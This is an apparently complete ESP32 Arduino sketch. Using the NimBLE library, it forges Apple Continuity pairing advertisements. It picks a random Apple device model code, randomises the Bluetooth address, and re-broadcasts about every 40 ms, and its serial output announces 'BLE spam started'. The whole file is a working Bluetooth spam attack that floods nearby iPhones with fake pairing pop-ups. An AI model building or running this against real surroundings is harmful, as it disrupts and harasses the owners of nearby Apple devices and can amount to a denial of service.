#include <NimBLEDevice.h>

const uint8_t APPLE_MODELS[][2] = {
  {0x02,0xe6},{0x0a,0x20},{0x0e,0x20},{0x0a,0x07},{0x0c,0x0e},{0x07,0x2f},
  {0x05,0x0a},{0x06,0x0d},{0x06,0x09},{0x05,0x09},{0x05,0x06},{0x03,0x02},
};

void advertiseApple() {
  uint8_t addr[6];
  esp_fill_random(addr, 6);
  addr[5] |= 0xC0;
  NimBLEDevice::setOwnAddr(addr);
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);

  NimBLEAdvertisementData data;
  const uint8_t* model = APPLE_MODELS[random(sizeof(APPLE_MODELS) / 2)];
  uint8_t p[31];
  int i = 0;
  p[i++] = 0x1e;
  p[i++] = 0xff;
  p[i++] = 0x4c; p[i++] = 0x00;
  p[i++] = 0x07;
  p[i++] = 0x19;
  p[i++] = 0x07;
  p[i++] = model[0]; p[i++] = model[1];
  p[i++] = 0x55;
  while (i < 31) p[i++] = random(256);
  data.addData((const uint8_t*)p, 31);

  NimBLEAdvertising* pAdv = NimBLEDevice::getAdvertising();
  pAdv->stop();
  pAdv->setAdvertisementData(data);
  pAdv->start();
}

void setup() {
  Serial.begin(115200);
  NimBLEDevice::init("");
  Serial.println("BLE spam started");
}

void loop() {
  advertiseApple();
  delay(40);
}
